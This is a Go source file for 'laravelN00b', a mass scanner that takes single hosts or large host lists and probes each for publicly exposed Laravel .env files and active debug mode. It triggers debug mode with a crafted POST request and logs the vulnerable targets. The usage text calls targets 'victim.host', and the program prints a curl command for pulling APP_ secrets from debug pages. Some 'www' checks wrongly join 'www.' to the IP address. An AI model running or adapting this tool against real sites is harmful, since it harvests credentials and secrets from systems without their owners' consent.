package main

import (
	"bufio"
	"flag"
	"fmt"
	"net"
	"net/http"
	"os"
	"os/signal"
	"regexp"
	"strconv"
	"strings"
	"sync/atomic"
	"syscall"
	"time"

	"github.com/briandowns/spinner"
	"github.com/christophwitzko/go-curl"
)

// paused is set to 1 when Ctrl+C is pressed
var paused int32

func sendReq(hostname string) string {
	err, str, _ := curl.String(hostname)
	if err != nil {
		return ""
	}
	err, _, _ = curl.Bytes(hostname)
	if err != nil {
		return ""
	}
	return str
}

func otherMethods(hostname string) string {

	cb := func(st curl.IoCopyStat) error {
		if st.Response != nil {
		}
		return nil
	}
	_, str, _ := curl.String(
		hostname, cb, "method=", "POST",
		"data=", strings.NewReader("{\"asd\": \"test\"}"),
		"disablecompression=", true,
		"header=", http.Header{"X-My-Header": {"laravelN00b"}},
	)

	return str
}

func envOrNot(response string) bool {
	envFound := regexp.MustCompile("APP([a-zA-Z_]+)=")
	if len(envFound.FindStringSubmatch(response)) > 0 {
		return true
	}
	return false
}

func debugOrNot(response string) bool {
	debugFound := regexp.MustCompile("APP([a-zA-Z_]+)</td>")
	if len(debugFound.FindStringSubmatch(response)) > 0 {
		return true
	}
	return false
}

func printBanner(target string) {
	fmt.Println(`
	_                              _ _   _  ___   ___  _     
	| |    __ _ _ __ __ ___   _____| | \ | |/ _ \ / _ \| |__  
	| |   / _  | '__/ _  \ \ / / _ \ |  \| | | | | | | | '_ \ 
	| |__| (_| | | | (_| |\ V /  __/ | |\  | |_| | |_| | |_) |
	|_____\__,_|_|  \__,_| \_/ \___|_|_| \_|\___/ \___/|_.__/ 
    	Laravel .env file checker. ( Scan domain and IP )                                     
	Host : ` + target + `
	Sponsored by : bekchy.com
	`)
}

// logResult appends a finding to the results output file
func logResult(outputPath string, line string) {
	f, err := os.OpenFile(outputPath, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
	if err != nil {
		return
	}
	defer f.Close()
	f.WriteString(line + "\n")
}

// scanHost scans a single host and returns findings
func scanHost(host string, outputFile string) {
	addresses, _ := net.LookupIP(host)

	ip := ""
	for i := 0; i < len(addresses); i++ {
		segments := strings.SplitAfter(addresses[i].String(), " ")
		ip = segments[0]
	}

	s := spinner.New(spinner.CharSets[9], 100*time.Millisecond)
	s.Start()
	s.Restart()
	fmt.Printf("\033[1;34m%s\033[0m", "Checking .env in : "+"http://"+host+"/ \n")

	firstReq := envOrNot(sendReq("http://" + host + "/.env"))

	if firstReq == false {
		s.Restart()
		fmt.Printf("\033[1;34m%s\033[0m", "Checking .env in : "+"https://"+host+"/ \n")

		firstReq := envOrNot(sendReq("https://" + host + "/.env"))
		if firstReq == false {
			s.Restart()
			fmt.Printf("\033[1;34m%s\033[0m", "Checking .env in : "+"http://"+ip+"/ \n")

			firstReq := envOrNot(sendReq("http://" + ip + "/.env"))
			if firstReq == false {

				s.Restart()
				fmt.Printf("\033[1;34m%s\033[0m", "Checking .env in : "+"http://www."+host+"/ \n")
				firstReq := envOrNot(sendReq("http://www." + ip + "/.env"))
				if firstReq == false {

					s.Restart()
					fmt.Printf("\033[1;34m%s\033[0m", "Checking .env in : "+"https://www."+host+"/ \n")
					firstReq := envOrNot(sendReq("https://www." + ip + "/.env"))
					if firstReq == false {
						fmt.Printf("\033[1;31m%s\033[0m", ".env Not Found \n")
					} else {
						s.Restart()
						fmt.Printf("\033[1;36m%s\033[0m", ".env Found : "+"https://www."+ip+"/.env \n")
						logResult(outputFile, "[ENV] "+host+" => https://www."+ip+"/.env")
					}

				} else {
					s.Restart()
					fmt.Printf("\033[1;36m%s\033[0m", ".env Found : "+"http://www."+ip+"/.env \n")
					logResult(outputFile, "[ENV] "+host+" => http://www."+ip+"/.env")
				}

			} else {
				s.Restart()
				fmt.Printf("\033[1;36m%s\033[0m", ".env Found : "+"http://"+ip+"/.env \n")
				logResult(outputFile, "[ENV] "+host+" => http://"+ip+"/.env")
			}
		} else {
			s.Restart()
			fmt.Printf("\033[1;36m%s\033[0m", ".env Found : "+"https://"+host+"/.env \n")
			logResult(outputFile, "[ENV] "+host+" => https://"+host+"/.env")
		}
	} else {
		s.Restart()
		fmt.Printf("\033[1;36m%s\033[0m", ".env Found : "+"http://"+host+"/.env \n")
		logResult(outputFile, "[ENV] "+host+" => http://"+host+"/.env")
	}

	s.Restart()
	fmt.Printf("\033[1;33m%s\033[0m", "--------------------------------------------------------- \n")
	fmt.Printf("\033[1;33m%s\033[0m", "Checking .env Debug Mode \n")

	denugCheck := debugOrNot(otherMethods("http://" + host))

	if denugCheck == false {

		denugCheck := debugOrNot(otherMethods("https://" + host))
		if denugCheck == false {
			s.Restart()
			fmt.Printf("\033[1;31m%s\033[0m", "Debug mode not active \n")
		} else {
			s.Restart()
			fmt.Printf("\033[1;36m%s\033[0m", "* Laravel Debug Mode Active send POST or PUT and read .env Variables. \n\n")
			fmt.Printf("\033[1;36m%s\033[0m", "Example curl Command:\ncurl -X POST https://"+host+" | grep APP_\n\n\n")
			logResult(outputFile, "[DEBUG] "+host+" => https://"+host+" (Debug Mode Active)")
		}

	} else {
		s.Restart()
		fmt.Printf("\033[1;36m%s\033[0m", "* Laravel Debug Mode Active send POST or PUT and read .env Variables. \n\n")
		fmt.Printf("\033[1;36m%s\033[0m", "Example curl Command:\ncurl -X POST http://"+host+" | grep APP_\n\n\n")
		logResult(outputFile, "[DEBUG] "+host+" => http://"+host+" (Debug Mode Active)")
	}

	s.Restart()
	s.Stop()
}

// countLines counts total non-empty lines in a file (for progress display)
func countLines(path string) int {
	f, err := os.Open(path)
	if err != nil {
		return 0
	}
	defer f.Close()

	count := 0
	sc := bufio.NewScanner(f)
	sc.Buffer(make([]byte, 1024*1024), 1024*1024)
	for sc.Scan() {
		if strings.TrimSpace(sc.Text()) != "" {
			count++
		}
	}
	return count
}

// loadProgress reads the last completed line number from the progress file
func loadProgress(path string) int {
	data, err := os.ReadFile(path)
	if err != nil {
		return 0
	}
	n, err := strconv.Atoi(strings.TrimSpace(string(data)))
	if err != nil {
		return 0
	}
	return n
}

// saveProgress writes the current line number to the progress file
func saveProgress(path string, lineNum int) {
	os.WriteFile(path, []byte(strconv.Itoa(lineNum)), 0644)
}

func main() {

	hostname := flag.String("hostname", "", "Please input hostname")
	listFile := flag.String("list", "", "Path to a file containing hostnames (one per line)")
	outputFile := flag.String("output", "results.txt", "Output file to save findings")
	resetProgress := flag.Bool("reset", false, "Reset saved progress and start from the beginning")
	flag.Parse()

	if *hostname == "" && *listFile == "" {
		fmt.Println("Usage: laravelN00b --hostname victim.host")
		fmt.Println("       laravelN00b --list hosts.txt")
		fmt.Println("       laravelN00b --list hosts.txt --output results.txt")
		fmt.Println("       laravelN00b --list hosts.txt --reset")
		fmt.Println("")
		fmt.Println("Press Ctrl+C to pause. Run the same command again to resume.")
		os.Exit(1)
	}

	if *listFile != "" {
		progressFile := *listFile + ".progress"

		// Handle --reset flag
		if *resetProgress {
			os.Remove(progressFile)
			fmt.Printf("\033[1;32m%s\033[0m", "Progress reset. Starting fresh.\n\n")
		}

		// Load saved progress
		startFrom := loadProgress(progressFile)
		if startFrom > 0 {
			fmt.Printf("\033[1;33m%s\033[0m", fmt.Sprintf("Resuming from host #%d (progress saved in %s)\n", startFrom+1, progressFile))
			fmt.Printf("\033[1;33m%s\033[0m", "Press Ctrl+C at any time to pause and save progress.\n\n")
		} else {
			fmt.Printf("\033[1;33m%s\033[0m", "Press Ctrl+C at any time to pause and save progress.\n\n")
		}

		// Setup Ctrl+C signal handler
		sigChan := make(chan os.Signal, 1)
		signal.Notify(sigChan, os.Interrupt, syscall.SIGTERM)
		go func() {
			<-sigChan
			atomic.StoreInt32(&paused, 1)
			fmt.Printf("\n\033[1;33m%s\033[0m", ">>> Ctrl+C received! Finishing current host and saving progress...\n")
		}()

		// Count total lines for progress display
		fmt.Printf("\033[1;34m%s\033[0m", "Counting hosts in list... ")
		total := countLines(*listFile)
		fmt.Printf("\033[1;32m%s\033[0m", fmt.Sprintf("%d hosts found.\n\n", total))

		// Open and stream file line by line (memory efficient for huge files)
		file, err := os.Open(*listFile)
		if err != nil {
			fmt.Printf("\033[1;31m%s\033[0m", "Error opening list file: "+err.Error()+"\n")
			os.Exit(1)
		}
		defer file.Close()

		scanner := bufio.NewScanner(file)
		scanner.Buffer(make([]byte, 1024*1024), 1024*1024)

		lineNum := 0
		for scanner.Scan() {
			line := strings.TrimSpace(scanner.Text())
			if line == "" {
				continue
			}
			lineNum++

			// Skip already-processed hosts
			if lineNum <= startFrom {
				continue
			}

			// Check if paused (Ctrl+C was pressed)
			if atomic.LoadInt32(&paused) == 1 {
				saveProgress(progressFile, lineNum-1)
				fmt.Printf("\n\033[1;32m%s\033[0m", fmt.Sprintf("Progress saved at host #%d/%d.\n", lineNum-1, total))
				fmt.Printf("\033[1;32m%s\033[0m", "Run the same command to resume:\n")
				fmt.Printf("\033[1;36m%s\033[0m", fmt.Sprintf("  laravelN00b --list %s --output %s\n\n", *listFile, *outputFile))
				os.Exit(0)
			}

			fmt.Printf("\033[1;33m%s\033[0m", fmt.Sprintf("========= [%d/%d] %s =========\n", lineNum, total, line))
			printBanner(line)
			scanHost(line, *outputFile)
			fmt.Println()

			// Save progress after each host
			saveProgress(progressFile, lineNum)

			// Check again after scan completes
			if atomic.LoadInt32(&paused) == 1 {
				fmt.Printf("\n\033[1;32m%s\033[0m", fmt.Sprintf("Progress saved at host #%d/%d.\n", lineNum, total))
				fmt.Printf("\033[1;32m%s\033[0m", "Run the same command to resume:\n")
				fmt.Printf("\033[1;36m%s\033[0m", fmt.Sprintf("  laravelN00b --list %s --output %s\n\n", *listFile, *outputFile))
				os.Exit(0)
			}
		}

		// All done — clean up progress file
		os.Remove(progressFile)
		fmt.Printf("\n\033[1;32m%s\033[0m", fmt.Sprintf("Scan complete! All %d hosts processed.\n", total))
		fmt.Printf("\033[1;32m%s\033[0m", fmt.Sprintf("Results saved to: %s\n", *outputFile))

	} else {
		printBanner(*hostname)
		scanHost(*hostname, *outputFile)
	}
}
